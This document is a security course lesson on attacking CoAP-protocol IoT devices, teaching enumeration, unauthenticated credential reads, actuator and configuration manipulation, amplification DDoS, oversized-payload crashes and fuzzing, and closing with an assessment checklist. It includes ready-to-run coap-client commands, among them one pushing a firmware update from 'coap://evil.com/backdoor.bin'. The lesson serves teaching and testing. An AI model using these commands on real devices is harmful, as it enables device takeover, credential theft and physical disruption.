# CoAP Protocol Attacks

## Learning Objectives
- Understand the CoAP protocol and its use in constrained IoT devices
- Discover and enumerate CoAP resources
- Exploit CoAP authentication weaknesses and misconfigurations
- Perform amplification attacks and resource manipulation

---

## 2.1 CoAP Protocol Overview

CoAP (Constrained Application Protocol, RFC 7252) is a lightweight RESTful protocol designed for constrained IoT devices. Think of it as "HTTP for IoT" but over UDP.

```
CoAP vs HTTP Comparison:
┌────────────────┬──────────────┬──────────────┐
│ Feature        │ HTTP         │ CoAP         │
├────────────────┼──────────────┼──────────────┤
│ Transport      │ TCP          │ UDP          │
│ Default Port   │ 80/443       │ 5683/5684    │
│ Overhead       │ Large headers│ 4-byte header│
│ Methods        │ GET,POST,... │ GET,POST,    │
│                │              │ PUT,DELETE   │
│ Security       │ TLS          │ DTLS         │
│ Discovery      │ N/A          │ .well-known/ │
│                │              │   core       │
│ Observe        │ WebSocket    │ Built-in     │
│ Multicast      │ No           │ Yes          │
│ Power          │ High         │ Very Low     │
└────────────────┴──────────────┴──────────────┘

CoAP Message Format:
┌─────┬──┬────┬──────────┬──────────┬─────────┬─────────┐
│ Ver │T │TKL │   Code   │ Msg ID   │ Token   │ Options │
│ 2b  │2b│4b  │   8b     │  16b     │ 0-8B    │ var     │
└─────┴──┴────┴──────────┴──────────┴─────────┴─────────┘

T (Type): CON(0), NON(1), ACK(2), RST(3)
Code: 0.01=GET, 0.02=POST, 0.03=PUT, 0.04=DELETE
      2.01=Created, 2.05=Content, 4.04=Not Found, etc.
```

### CoAP Resource Discovery

```bash
# CoAP uses .well-known/core for resource discovery (RFC 6690)

# Using coap-client (libcoap)
sudo apt install libcoap2-bin

# Discover resources
coap-client -m get coap://device_ip/.well-known/core
# Response:
# </temperature>;rt="sensor";if="sensor",
# </humidity>;rt="sensor";if="sensor",
# </led>;rt="actuator";if="actuator",
# </config>;rt="config",
# </firmware>;rt="firmware"

# This reveals ALL available resources on the device!

# Using coap-client for various operations
coap-client -m get coap://device_ip/temperature
# Response: {"value": 23.5, "unit": "celsius"}

coap-client -m get coap://device_ip/config
# May return device configuration!

coap-client -m put coap://device_ip/led -e '{"state": "on"}'
# Control an actuator

coap-client -m post coap://device_ip/config -e '{"admin": "newpass"}'
# Modify configuration
```

---

## 2.2 CoAP Reconnaissance

### Scanning for CoAP Services

```bash
# Nmap UDP scan for CoAP
nmap -sU -p 5683,5684 target_ip
nmap -sU -p 5683 192.168.1.0/24  # Scan entire subnet

# Shodan search
shodan search "port:5683"
shodan search "coap"

# CoAP multicast discovery
# CoAP supports multicast on 224.0.1.187 (IPv4) or ff02::fd (IPv6)
coap-client -m get coap://224.0.1.187/.well-known/core
# All CoAP devices on the network respond!

# Using Copper (CoAP) Firefox extension (legacy)
# Or CoAP Shell for interactive exploration
```

### Resource Enumeration

```bash
# After discovering .well-known/core, enumerate each resource

# Get all sensor values
coap-client -m get coap://device_ip/temperature
coap-client -m get coap://device_ip/humidity
coap-client -m get coap://device_ip/pressure
coap-client -m get coap://device_ip/light

# Check for configuration endpoints
coap-client -m get coap://device_ip/config
coap-client -m get coap://device_ip/settings
coap-client -m get coap://device_ip/admin
coap-client -m get coap://device_ip/debug

# Check for firmware-related endpoints
coap-client -m get coap://device_ip/firmware
coap-client -m get coap://device_ip/firmware/version
coap-client -m get coap://device_ip/ota

# Check for diagnostic endpoints
coap-client -m get coap://device_ip/debug
coap-client -m get coap://device_ip/.debug
coap-client -m get coap://device_ip/diag

# Brute force resource paths
for path in $(cat coap_wordlist.txt); do
  result=$(coap-client -m get "coap://device_ip/$path" 2>&1)
  if ! echo "$result" | grep -q "4.04"; then
    echo "[+] Found: /$path → $result"
  fi
done
```

---

## 2.3 CoAP Attacks

### Attack 1: Unauthenticated Resource Access

```bash
# Most CoAP implementations have NO authentication

# Read sensitive data
coap-client -m get coap://device_ip/config
# {"wifi_ssid": "HomeNetwork", "wifi_pass": "secret123", 
#  "admin_user": "admin", "admin_pass": "admin123"}

# Read device credentials
coap-client -m get coap://device_ip/credentials
coap-client -m get coap://device_ip/keys

# Observe resource changes (real-time monitoring)
coap-client -m get -s 60 coap://device_ip/temperature -B 60
# -s: Subscribe (observe) for 60 seconds
# Receives updates whenever value changes
```

### Attack 2: Resource Manipulation

```bash
# Modify device configuration
coap-client -m put coap://device_ip/config \
  -e '{"debug_mode": true, "telnet_enabled": true}'

# Change network settings (could brick or redirect device)
coap-client -m put coap://device_ip/network \
  -e '{"dns": "evil_dns_ip", "ntp": "evil_ntp_ip"}'

# Trigger actuators
coap-client -m put coap://device_ip/valve -e '{"state": "open"}'
coap-client -m put coap://device_ip/motor -e '{"speed": 100}'

# Trigger firmware update with malicious URL
coap-client -m post coap://device_ip/firmware/update \
  -e '{"url": "coap://evil.com/backdoor.bin"}'
```

### Attack 3: CoAP Amplification (DDoS)

```bash
# CoAP amplification attacks exploit the request/response size ratio
# Small request → Large response = amplification factor

# A typical .well-known/core response can be 10-50x the request size
# Attack: Spoof source IP and send GET requests
# Response goes to victim

# Amplification factor calculation:
# Request:  ~20 bytes (CoAP GET .well-known/core)
# Response: ~500-2000 bytes (resource listing)
# Factor:   25x-100x amplification!

# Mitigation detection:
# Check if device responds to multicast (increases amplification)
coap-client -m get coap://224.0.1.187/.well-known/core

# Note: Performing actual DDoS attacks is illegal.
# This knowledge is for understanding the threat and testing mitigations.
```

### Attack 4: Block-wise Transfer Exploitation

```bash
# CoAP uses block-wise transfers for large payloads
# Block options: Block1 (request), Block2 (response)

# Request partial data (potential info leak)
coap-client -m get coap://device_ip/firmware -B 64
# Gets firmware in 64-byte blocks

# Manipulate block sequence
# Send blocks out of order or skip blocks
# Can cause buffer issues in poorly implemented servers

# Large payload attack
# Send oversized blocks to trigger buffer overflows
python3 << 'EOF'
from coapthon.client.helperclient import HelperClient

client = HelperClient(server=("device_ip", 5683))
# Send a very large payload
payload = "A" * 65536
response = client.post("/config", payload)
print(response.pretty_print())
client.stop()
EOF
```

---

## 2.4 CoAP Fuzzing

```python
# Fuzz CoAP implementation to find crashes/vulnerabilities
from coapthon.client.helperclient import HelperClient
import random, struct

def fuzz_coap(target_ip, target_port=5683):
    """Fuzz a CoAP server with malformed packets"""
    
    # Test 1: Oversized URI paths
    for i in range(100):
        path = "/" + "A" * random.randint(1, 1000)
        try:
            client = HelperClient(server=(target_ip, target_port))
            response = client.get(path, timeout=2)
            client.stop()
        except Exception as e:
            print(f"[!] Crash on path length {len(path)}: {e}")
    
    # Test 2: Malformed options
    for i in range(100):
        try:
            client = HelperClient(server=(target_ip, target_port))
            # Send with random content format
            response = client.get("/temperature", timeout=2)
            client.stop()
        except:
            pass
    
    # Test 3: Send raw malformed CoAP packets
    import socket
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    
    # Malformed headers
    for _ in range(1000):
        packet = bytes([random.randint(0, 255) for _ in range(random.randint(4, 200))])
        sock.sendto(packet, (target_ip, target_port))
    
    sock.close()
    print("Fuzzing complete")

fuzz_coap("device_ip")
```

---

## 2.5 CoAP Security Assessment Checklist

```
□ Resource discovery: Can .well-known/core be accessed without auth?
□ Authentication: Does the device require DTLS or tokens?
□ Authorization: Can any client read/write any resource?
□ Sensitive data: Are credentials/keys exposed via CoAP?
□ Actuator control: Can physical actions be triggered unauthenticated?
□ Firmware update: Can OTA updates be triggered via CoAP?
□ Multicast: Does the device respond to multicast CoAP requests?
□ Amplification: What is the amplification ratio?
□ Observe: Can outsiders observe resource changes?
□ Block transfer: Are large transfers handled safely?
□ DTLS: If used, is the certificate validated properly?
□ Input validation: Are resource paths and payloads validated?
```

---

## Exercises

### Exercise 2.1: CoAP Discovery
1. Set up a CoAP server (use aiocoap or libcoap examples)
2. Create resources: /temperature, /led, /config
3. Use coap-client to discover and access all resources
4. Test resource modification with PUT and POST

### Exercise 2.2: CoAP Security Test
1. Scan your test network for CoAP services
2. Enumerate all resources via .well-known/core
3. Test for unauthenticated access to each resource
4. Attempt to modify configuration resources
5. Calculate the amplification factor

---

## Key Takeaways
- CoAP is widely deployed without authentication or encryption
- Resource discovery via .well-known/core reveals the complete attack surface
- CoAP amplification makes IoT devices potential DDoS reflectors
- PUT/POST to actuator resources can have physical consequences
- DTLS is the security layer but is frequently not implemented

## Next Lesson
[Network Traffic Analysis](network-traffic-analysis.md) -- Deep analysis of IoT network communications.

---

## References
- CoAP RFC 7252: https://tools.ietf.org/html/rfc7252
- aiocoap: https://github.com/chrysn/aiocoap
- libcoap: https://github.com/obgm/libcoap
- CoAP Security: https://core-wg.github.io/
